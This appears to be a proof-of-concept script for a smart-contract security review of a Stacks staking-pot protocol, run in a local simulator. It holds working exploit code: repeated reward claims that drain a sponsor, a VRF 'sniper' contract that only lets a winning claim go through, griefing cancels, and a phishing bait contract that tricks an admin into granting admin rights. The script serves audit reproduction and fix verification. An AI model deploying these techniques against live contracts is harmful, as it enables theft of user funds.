// PoCs for docs v5/security-review.md.
// Needs @stacks/clarinet-sdk >= 4.3.0 (3.x rejects clarity_version 7).
// Run from v5/simnet-ai: node poc/security-review-poc.mjs <sponsor-drain|jackpot-grind|cancel-after-unlock|cancel-fresh|admin-phish|sponsor-cycles12|two-sponsors [both]>
import { initSimnet } from "@stacks/clarinet-sdk";
import { Cl, ClarityType, cvToString } from "@stacks/transactions";
import { readFileSync } from "node:fs";
import assert from "node:assert/strict";
const simnet = await initSimnet("Clarinet.toml");
globalThis.simnet = simnet;
const P = await import("../tests/activate-protocol.ts");

const STX = 1_000_000;
const acc = simnet.getAccounts();
const deployer = acc.get("deployer"), w = (n) => acc.get(`wallet_${n}`);
const lp = w(7), attacker = w(8);
const src = (n) => readFileSync(`contracts/${n}.clar`, "utf8");
const s = (r) => cvToString(r);
const stx = (a) => simnet.getAssetsMap().get("STX")?.get(a) ?? 0n;
const sbtc = (a) => { for (const [k, m] of simnet.getAssetsMap()) if (k.includes("sbtc")) return m.get(a) ?? 0n; return 0n; };
const isOk = (r) => r.type === ClarityType.ResponseOk || r.type === "ok";
function call(c, f, args, sender, quiet = false) {
  const r = simnet.callPublicFn(c, f, args, sender);
  if (!quiet) console.log(`  ${c.split(".")[1]}.${f} by ${sender.slice(0, 6)} @burn ${simnet.burnBlockHeight} => ${s(r.result)}`);
  return r;
}
const RULES = Cl.list([
  Cl.tuple({ label: Cl.stringAscii("rule-1"), state: Cl.bool(true), required: Cl.uint(10), score: Cl.uint(300) }),
  Cl.tuple({ label: Cl.stringAscii("rule-2"), state: Cl.bool(true), required: Cl.uint(2), score: Cl.uint(500) }),
]);

function boot() {
  simnet.deployContract("init-admin-late", src("init-admin"), { clarityVersion: 7 }, deployer);
  P.activateStakingStack(deployer, []);
  simnet.transferSTX(1_000_000 * STX, `${deployer}.fastpool`, lp);
  P.fundAndStakeFastpoolThreshold(deployer, lp);
  P.ensureJoinWindow(deployer, [w(1), lp], 40);
}
function deploySponsor(name) {
  simnet.deployContract(name, src("stackspot-sponsor"), { clarityVersion: 7 }, deployer);
  assert.ok(isOk(call(`${deployer}.${name}`, "sponsor-platform",
    [Cl.uint(5000 * STX), Cl.uint(10), Cl.stringAscii("logo"), Cl.stringAscii("desc"), RULES], deployer).result));
}
function deployPot(kind, name, owner, initArgs) {
  const d = simnet.deployContract(name, src(kind), { clarityVersion: 7 }, owner);
  const r = call(`${owner}.${name}`, "init-pot", initArgs, owner);
  assert.ok(isOk(r.result), "init-pot");
  return `${owner}.${name}`;
}
const potCv = (id) => Cl.contractPrincipal(...id.split("."));
function mineTo(h) { P.mineUntilBurnHeight(deployer, h, []); }

const scenario = process.argv[2];
boot();

if (scenario === "sponsor-drain") {
  deploySponsor("sponsor-1");
  const sp = `${deployer}.sponsor-1`;
  // Attacker's own crowd-fund copy (allowlisted hash), funding address = attacker, attaches sponsor-1 without its consent.
  const pot = deployPot("crowd-fund", "evil-pot", attacker,
    [Cl.uint(1), Cl.uint(100 * STX), Cl.uint(1), Cl.stringAscii("evil"), Cl.principal(attacker), potCv(`${attacker}.evil-pot`), Cl.list([Cl.contractPrincipal(deployer, "sponsor-1")])]);
  assert.ok(isOk(call(pot, "join-pot", [Cl.uint(100 * STX)], attacker).result));
  P.ensureJoinWindow(deployer, [], 40);
  assert.ok(isOk(call(pot, "start-pot", [potCv(pot)], attacker).result));
  const rel = P.potRewardRelease(pot, attacker);
  mineTo(rel + 1);
  // make sure the sponsor holds a reward pool (as if it accrued yield): fund via protocol-mint (sBTC deposit role)
  const m = simnet.callPublicFn("sbtc-token", "protocol-mint", [Cl.uint(100_000), Cl.principal(sp), Cl.bufferFromHex("01")], deployer);
  console.log("  seed sponsor pool:", s(m.result), "sponsor sBTC =", sbtc(sp));
  const sp0 = sbtc(sp), a0 = sbtc(attacker);
  assert.ok(isOk(call(pot, "claim-pot-reward", [potCv(pot), Cl.list([Cl.contractPrincipal(deployer, "sponsor-1")])], attacker).result));
  console.log(`  after claim #1: sponsor sBTC ${sp0} -> ${sbtc(sp)}, attacker sBTC +${sbtc(attacker) - a0}`);
  // keep rule-0 (pot STX balance >= 10 uSTX) satisfied after principals were returned
  simnet.transferSTX(10, pot, attacker);
  const sp1 = sbtc(sp), a1 = sbtc(attacker);
  let n = 0;
  for (let i = 0; i < 5; i++) {
    const r = call(pot, "claim-pot-reward", [potCv(pot), Cl.list([Cl.contractPrincipal(deployer, "sponsor-1")])], attacker);
    if (isOk(r.result)) n++;
  }
  const drained = sp1 - sbtc(sp), gained = sbtc(attacker) - a1;
  console.log(`RESULT sponsor-drain: ${n} repeat claims after session end; sponsor sBTC ${sp1} -> ${sbtc(sp)} (drained ${drained}); attacker gained ${gained} sBTC; platform ${sbtc(deployer.replace(/.*/, "ST140MXYA1DSF1R0VZ5YGGQ5XR9FT5H7YTWVGFMJQ"))}`);
  // Pre-fix sponsor: drained 1500 (5 x 300). With the V5-01 fix the repeats pay nothing.
  console.log(drained === 0n ? "V5-01 FIXED: repeated claims took nothing from the sponsor" : "V5-01 REPRODUCED");
  assert.ok(drained === 0n || drained === 1500n);
}

if (scenario === "cancel-after-unlock") {
  const pot = deployPot("crowd-fund", "cf", w(2),
    [Cl.uint(1), Cl.uint(100 * STX), Cl.uint(2), Cl.stringAscii("cf"), Cl.principal(w(2)), potCv(`${w(2)}.cf`), Cl.list([])]);
  call(pot, "join-pot", [Cl.uint(100 * STX)], w(1));
  call(pot, "join-pot", [Cl.uint(100 * STX)], w(3));
  P.ensureJoinWindow(deployer, [], 40);
  assert.ok(isOk(call(pot, "start-pot", [potCv(pot)], w(2)).result));
  const cfg = simnet.callReadOnlyFn(pot, "get-pool-config", [], w(2)).result;
  console.log("  pool-config", s(cfg));
  const cycleEnd = Number(cfg.value.value["cycle-end"].value), rel = Number(cfg.value.value["reward-release"].value);
  mineTo(cycleEnd + 1); // STX unlocked on chain from here; claim not allowed until reward-release
  const early = call(pot, "claim-pot-reward", [potCv(pot), Cl.list([])], w(6));
  assert.equal(s(early.result), "(err u1402)");
  const c = call(pot, "cancel-pot", [potCv(pot)], w(6)); // unrelated griefer
  assert.ok(isOk(c.result));
  mineTo(rel + 1);
  // rewards still owed to the pot by the signer manager: settle+payout are permissionless
  const cycles = simnet.callReadOnlyFn(pot, "get-reward-cycles", [], w(2)).result;
  console.log("  reward cycles", s(cycles));
  for (const cv of (cycles.value ?? cycles.list)) {
    simnet.callPublicFn("fastpool", "claim-rewards", [Cl.list([]), cv], deployer);
    const st = simnet.callPublicFn("fastpool", "settle-staker-rewards", [Cl.principal(pot), cv, Cl.none()], w(6));
    console.log("  settle", s(cv), s(st.result));
  }
  const po = simnet.callPublicFn("fastpool", "payout", [Cl.principal(pot)], w(6));
  console.log("  payout to pot", s(po.result));
  const late = call(pot, "claim-pot-reward", [potCv(pot), Cl.list([])], w(2));
  console.log(`RESULT cancel-after-unlock: cancel ok at burn in (cycle-end, reward-release); later claim ${s(late.result)}; pot sBTC stuck = ${sbtc(pot)}; funding-address got ${sbtc(w(2))}`);
  assert.equal(s(late.result), "(err u1404)");
}

if (scenario === "jackpot-grind") {
  const pot = deployPot("jackpot", "jp", w(2),
    [Cl.uint(1), Cl.uint(100 * STX), Cl.uint(5), Cl.stringAscii("jp"), potCv(`${w(2)}.jp`), Cl.list([])]);
  for (const n of [1, 3, 4, 5, 8]) call(pot, "join-pot", [Cl.uint(100 * STX)], w(n), true);
  P.ensureJoinWindow(deployer, [], 40);
  assert.ok(isOk(call(pot, "start-pot", [potCv(pot)], w(2)).result));
  mineTo(P.potRewardRelease(pot, w(2)) + 1);
  // Attacker (participant wallet_8) deploys a sniper: claim only when the VRF picks the attacker in this very tx.
  const SNIPER = `(define-public (snipe)
  (let ((w (unwrap-panic (contract-call? '${pot} get-winner))))
    (asserts! (is-eq (get winner-address w) tx-sender) (err u777))
    (contract-call? '${pot} claim-pot-reward '${pot} (list))))`;
  simnet.deployContract("sniper", SNIPER, { clarityVersion: 7 }, attacker);
  const a0 = sbtc(attacker);
  let tries = 0, res;
  do { tries++; res = simnet.callPublicFn(`${attacker}.sniper`, "snipe", [], attacker).result; } while (!isOk(res) && tries < 60);
  const wv = simnet.callReadOnlyFn(pot, "get-pot-details", [], attacker).result.value.value["winners-values"];
  console.log(`RESULT jackpot-grind: claim landed after ${tries} attempt(s) (failed attempts reverted with u777); stored winner = ${s(wv)}; attacker sBTC +${sbtc(attacker) - a0}`);
  assert.ok(s(wv).includes(attacker));
}

if (scenario === "admin-phish") {
  const BAIT = `(define-public (claim-airdrop)
  (contract-call? '${deployer}.stackspots add-update-admin-status '${attacker} true))`;
  simnet.deployContract("bait", BAIT, { clarityVersion: 7 }, attacker);
  const direct = call(`${deployer}.stackspots`, "add-update-admin-status", [Cl.principal(attacker), Cl.bool(true)], attacker);
  assert.equal(s(direct.result), "(err u1101)");
  const r = call(`${attacker}.bait`, "claim-airdrop", [], deployer);
  const isAdm = simnet.callReadOnlyFn(`${deployer}.stackspots`, "is-admin", [], attacker).result;
  // attacker now allowlists any code hash (e.g. its own bait contract as a "platform sponsor")
  const allow = call(`${deployer}.stackspots`, "update-platform-sponsor-contract", [Cl.principal(`${attacker}.bait`), Cl.bool(true)], attacker);
  console.log(`RESULT admin-phish: direct ${s(direct.result)}; via bait ${s(r.result)}; attacker is-admin ${s(isAdm)}; attacker allowlists ${s(allow.result)}`);
}

if (scenario === "sponsor-cycles12") {
  simnet.deployContract("sp12", src("stackspot-sponsor"), { clarityVersion: 7 }, deployer);
  call(`${deployer}.sp12`, "sponsor-platform", [Cl.uint(5000 * STX), Cl.uint(12), Cl.stringAscii("l"), Cl.stringAscii("d"), RULES], deployer);
  let rc; try { rc = s(simnet.callReadOnlyFn(`${deployer}.sp12`, "get-reward-cycles", [], deployer).result); } catch (e) { rc = "RUNTIME: " + String(e.message).slice(0, 160); }
  console.log(`RESULT sponsor-cycles12: get-reward-cycles => ${rc}`);
}

if (scenario === "two-sponsors") {
  deploySponsor("sponsor-1"); deploySponsor("sponsor-2");
  const sps = [Cl.contractPrincipal(deployer, "sponsor-1"), Cl.contractPrincipal(deployer, "sponsor-2")];
  const pot = deployPot("jackpot", "p2", w(2), [Cl.uint(1), Cl.uint(100 * STX), Cl.uint(2), Cl.stringAscii("p2"), potCv(`${w(2)}.p2`), Cl.list(sps)]);
  call(pot, "join-pot", [Cl.uint(100 * STX)], w(1)); call(pot, "join-pot", [Cl.uint(100 * STX)], w(3));
  P.ensureJoinWindow(deployer, [], 40);
  call(pot, "start-pot", [potCv(pot)], w(2));
  mineTo(P.potRewardRelease(pot, w(2)) + 1);
  for (const list of (process.argv[3] === "both" ? [sps] : [[sps[0]], [sps[1]], sps])) {
    try { const r = simnet.callPublicFn(pot, "claim-pot-reward", [potCv(pot), Cl.list(list)], w(2)); console.log("  claim with", list.length, "=>", s(r.result)); }
    catch (e) { console.log("  claim with", list.length, "=> RUNTIME", String(e.message).slice(0, 300)); }
  }
}

if (scenario === "cancel-fresh") {
  const pot = deployPot("crowd-fund", "fresh", w(2),
    [Cl.uint(1), Cl.uint(100 * STX), Cl.uint(2), Cl.stringAscii("fresh"), Cl.principal(w(2)), potCv(`${w(2)}.fresh`), Cl.list([])]);
  if (simnet.burnBlockHeight < 2200) simnet.mineEmptyBurnBlocks(2200 - simnet.burnBlockHeight);
  const c = call(pot, "cancel-pot", [potCv(pot)], w(6));
  const j = call(pot, "join-pot", [Cl.uint(100 * STX)], w(1));
  console.log(`RESULT cancel-fresh: griefer cancel of a pot nobody joined ${s(c.result)}; later join ${s(j.result)}`);
}
